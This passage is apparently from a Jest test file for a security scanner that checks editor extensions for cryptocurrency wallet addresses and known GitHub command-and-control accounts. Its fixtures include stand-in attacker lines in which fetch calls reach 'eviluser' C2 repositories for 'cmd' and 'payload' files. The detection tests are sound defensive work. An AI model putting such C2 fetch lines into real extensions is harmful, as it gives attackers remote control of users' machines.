    const contents = makeContents({ "extension.js": `const data = "${padding}+${btc}/";` });

    expect(checkWallets(evidence(contents), new Set())).toHaveLength(expected);
  });

  it("skips matches inside a long base64 run", () => {
    const contents = makeContents({
      "extension.js": `const wasm = ${makeWalletBlob(btc)};const w2 = ${makeWalletBlob(sol)};`,
    });

    expect(checkWallets(evidence(contents), new Set())).toHaveLength(0);
  });

  it("still detects matches in a short base64 run", () => {
    const contents = makeContents({
      "extension.js": `const data = ${makeWalletBlob(btc, 100)};`,
    });

    expect(checkWallets(evidence(contents), new Set())).toHaveLength(1);
  });

  it("still detects addresses in a string literal or URL next to a blob", () => {
    const contents = makeContents({
      "extension.js":
        `const wasm = "${"A".repeat(2000)}";` +
        `const a = "${btc}";` +
        `const u = "https://explorer.example/address/${sol}/tx";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings.map((f) => f.metadata?.["currency"])).toEqual(["BTC", "SOL"]);
  });

  it("detects a real occurrence after one skipped in a blob", () => {
    const contents = makeContents({
      "extension.js": `const wasm = ${makeWalletBlob(btc)};\nconst a = "${btc}";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["wallet"]).toBe(btc);
    expect(findings[0]?.location?.line).toBe(2);
  });

  it("still reports a known malicious wallet inside a blob", () => {
    const contents = makeContents({
      "extension.js": `const wasm = ${makeWalletBlob(sol)};`,
    });

    const findings = checkWallets(evidence(contents), new Set([sol]));

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("KNOWN_MALWARE_WALLET");
  });
});

describe("checkWallets known-wallet precedence", () => {
  it.each(["Ab12".repeat(11), "Li4u".repeat(11), "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb"])(
    "preserves a configured known wallet despite generic filters: %s",
    (wallet) => {
      const contents = makeContents({ "extension.js": `const data = ${makeWalletBlob(wallet)};` });

      const findings = checkWallets(evidence(contents), new Set([wallet]));

      expect(findings).toHaveLength(1);
      expect(findings[0]).toMatchObject({
        id: "KNOWN_MALWARE_WALLET",
        severity: "critical",
        location: { file: "extension.js", line: 1 },
        metadata: { wallet, knownMalicious: true },
      });
    },
  );

  it("reports a known wallet once per file at its first occurrence", () => {
    const wallet = "Ab12".repeat(11);
    const contents = makeContents({
      "extension.js": `const data = ${makeWalletBlob(wallet)};\nconst wallet = "${wallet}";`,
      "other.js": `const wallet = "${wallet}";`,
    });

    const findings = checkWallets(evidence(contents), new Set([wallet]));

    expect(findings.map(({ id, location }) => ({ id, location }))).toEqual([
      { id: "KNOWN_MALWARE_WALLET", location: { file: "extension.js", line: 1 } },
      { id: "KNOWN_MALWARE_WALLET", location: { file: "other.js", line: 1 } },
    ]);
  });
});

describe("checkWallets blockchain allowlist", () => {
  it("skips wallet detection for allowlisted blockchain extensions", () => {
    const contents = makeContentsWithPublisher(
      {
        "extension.js": `const ens = "0x00000000000C2E074eC69A0dFb2997BA6C7d2e1e";`,
      },
      "JuanBlanco",
      "solidity",
    );
    const allowlist = new Set(["JuanBlanco.solidity"]);

    const findings = checkWallets(evidence(contents), new Set(), allowlist);

    expect(findings).toHaveLength(0);
  });

  it("detects wallets in non-allowlisted extensions", () => {
    const contents = makeContentsWithPublisher(
      {
        "extension.js": `const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";`,
      },
      "unknown",
      "suspicious",
    );
    const allowlist = new Set(["JuanBlanco.solidity"]);

    const findings = checkWallets(evidence(contents), new Set(), allowlist);

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("CRYPTO_WALLET_DETECTED");
  });

  it("detects wallets when allowlist is undefined", () => {
    const contents = makeContentsWithPublisher(
      {
        "extension.js": `const eth = "0x742d35Cc6634C0532925a3b844Bc9e7595f8fE42";`,
      },
      "unknown",
      "extension",
    );

    const findings = checkWallets(evidence(contents), new Set(), undefined);

    expect(findings).toHaveLength(1);
  });
});

describe("checkWallets SOL validation", () => {
  it("filters out JS identifiers that match SOL pattern", () => {
    const contents = makeContents({
      "extension.js": `
        vscode.languages.registerDocumentSemanticTokensProvider();
        const handler = DidChangeConfigurationNotification2;
      `,
    });

    const findings = checkWallets(evidence(contents), new Set());

    // Should not flag any of these as SOL wallets
    expect(findings).toHaveLength(0);
  });

  it("detects real Solana addresses with digits distributed", () => {
    const contents = makeContents({
      "extension.js": `const wallet = "FvGoyLXBSPu2pwx788zuWdCtWX7Hy9mwk";`,
    });

    const findings = checkWallets(evidence(contents), new Set());

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["currency"]).toBe("SOL");
  });
});

describe("checkGithubC2", () => {
  it("returns empty when githubC2Accounts is empty", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/evil/repo")',
    });

    const findings = checkGithubC2(extractIocs(contents), new Set());
    expect(findings).toHaveLength(0);
  });

  it("detects github.com/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'const url = "https://github.com/eviluser/c2repo/raw/main/cmd.txt";',
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("KNOWN_GITHUB_C2");
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.metadata?.["account"]).toBe("eviluser");
    expect(findings[0]?.metadata?.["matched"]).toBe("github.com/eviluser/");
  });

  it("detects api.github.com/repos/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://api.github.com/repos/eviluser/c2/contents/cmd")',
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["matched"]).toBe("api.github.com/repos/eviluser/");
  });

  it("detects raw.githubusercontent.com/{account}/ pattern", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://raw.githubusercontent.com/eviluser/c2/main/payload")',
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["matched"]).toBe("raw.githubusercontent.com/eviluser/");
  });

  it("does not match unlisted accounts", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/legitimateuser/repo")',
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(0);
  });

  it("does not match partial account names", () => {
    const contents = makeContents({
      "extension.js": 'fetch("https://github.com/eviluserbot/repo/")',
    });

    // Trailing slash in pattern prevents partial match:
    // pattern is "github.com/eviluser/" but content has "github.com/eviluserbot/"
    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(0);
  });

  it("checks known GitHub C2 references regardless of file extension", () => {
    const contents = makeContents({
      "image.png": "https://github.com/eviluser/c2repo/",
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toMatchObject([{ id: "KNOWN_GITHUB_C2", location: { file: "image.png" } }]);
  });

  it("reports correct line number", () => {
    const contents = makeContents({
      "extension.js": [
        "// line 1",
        "// line 2",
        'const url = "https://github.com/eviluser/c2repo/";',
      ].join("\n"),
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.location?.line).toBe(3);
  });

  it("produces one finding per account per file", () => {
    const contents = makeContents({
      "extension.js": [
        'fetch("https://github.com/eviluser/repo1/");',
        'fetch("https://api.github.com/repos/eviluser/repo2/");',
        'fetch("https://raw.githubusercontent.com/eviluser/repo3/main/f");',
      ].join("\n"),
    });

    // The break ensures only the first matching pattern
    // produces a finding per account per file
    const findings = checkGithubC2(extractIocs(contents), new Set(["eviluser"]));
    expect(findings).toHaveLength(1);
  });

  it("detects multiple accounts in the same file", () => {
    const contents = makeContents({
      "extension.js": [
        'fetch("https://github.com/attacker1/c2/");',
        'fetch("https://github.com/attacker2/c2/");',
      ].join("\n"),
    });

    const findings = checkGithubC2(extractIocs(contents), new Set(["attacker1", "attacker2"]));
    expect(findings).toHaveLength(2);
  });
});
